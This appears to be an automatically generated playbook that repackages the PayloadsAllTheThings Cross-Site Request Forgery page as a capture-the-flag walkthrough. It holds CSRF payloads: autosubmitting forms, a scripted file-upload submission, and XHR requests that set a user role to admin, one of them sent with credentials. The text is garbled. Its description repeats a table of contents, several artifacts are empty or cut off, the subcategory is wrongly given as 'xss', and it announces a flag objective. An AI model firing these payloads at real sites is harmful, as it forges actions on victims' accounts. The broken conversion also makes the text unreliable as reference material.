# Cross-Site Request Forgery

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A917E21EF0071AEB`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Cross-Site Request Forgery/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Cross-Site%20Request%20Forgery/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology HTML GET - Requiring User Interaction HTML GET - No User Interaction HTML POST - Requiring User Interaction HTML POST - AutoSubmit - No User Interaction HTML POST - multipart/form-data With File Upload - Requiring User Interaction JSON GET - Simple Request JSON POST - Simple Request JSON POST - Complex Request Labs References

## Concept

Tools Methodology HTML GET - Requiring User Interaction HTML GET - No User Interaction HTML POST - Requiring User Interaction HTML POST - AutoSubmit - No User Interaction HTML POST - multipart/form-data With File Upload - Requiring User Interaction JSON GET - Simple Request JSON POST - Simple Request JSON POST - Complex Request Labs References

## Objective

Reproduce the documented solution for Cross-Site Request Forgery and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HTML GET - Requiring User Interaction
- HTML GET - No User Interaction
- HTML POST - Requiring User Interaction
- HTML POST - AutoSubmit - No User Interaction

## Tools

file

## Phases

### analysis: HTML GET - Requiring User Interaction

Perform the documented HTML GET - Requiring User Interaction step.

Documented artifact:
Click Me

### analysis: HTML GET - No User Interaction

Perform the documented HTML GET - No User Interaction step.

Documented artifact:

### analysis: HTML POST - Requiring User Interaction

Perform the documented HTML POST - Requiring User Interaction step.

Documented artifact:

### analysis: HTML POST - AutoSubmit - No User Interaction

Perform the documented HTML POST - AutoSubmit - No User Interaction step.

Documented artifact:

 
 

 

 document.getElementById("autosubmit").submit();

### exploitation: HTML POST - multipart/form-data With File Upload - Requiring User Interaction

Perform the documented HTML POST - multipart/form-data With File Upload - Requiring User Interaction step.

Documented artifact:

function launch(){
    const dT = new DataTransfer();
    const file = new File( [ "CSRF-filecontent" ], "CSRF-filename" );
    dT.items.add( file );
    document.xss[0].files = dT.files;

    document.xss.submit()
}

" enctype="multipart/form-data">

Submit Request

### analysis: JSON GET - Simple Request

Perform the documented JSON GET - Simple Request step.

Documented artifact:

var xhr = new XMLHttpRequest();
xhr.open("GET", "http://www.example.com/api/currentuser");
xhr.send();

### analysis: JSON POST - Simple Request

With XHR : With autosubmit send form, which bypasses certain browser protections such as the Standard option of Enhanced Tracking Protection in Firefox browser :

Documented artifact:

var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
//application/json is not allowed in a simple request. text/plain is the default
xhr.setRequestHeader("Content-Type", "text/plain");
//You will probably want to also try one or both of these
//xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
//xhr.setRequestHeader("Content-Type", "multipart/form-data");
xhr.send('{"role":admin}');

### analysis: JSON POST - Simple Request (command 2)

With XHR : With autosubmit send form, which bypasses certain browser protections such as the Standard option of Enhanced Tracking Protection in Firefox browser :

Documented artifact:

// this input will send : {"role":admin,"other":"="}
 

 document.getElementById("CSRF_POC").submit();

### analysis: JSON POST - Complex Request

Perform the documented JSON POST - Complex Request step.

Documented artifact:

var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json;charset=UTF-8");
xhr.send('{"role":admin}');

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Cross-Site Request Forgery/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Cross-Site%20Request%20Forgery/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
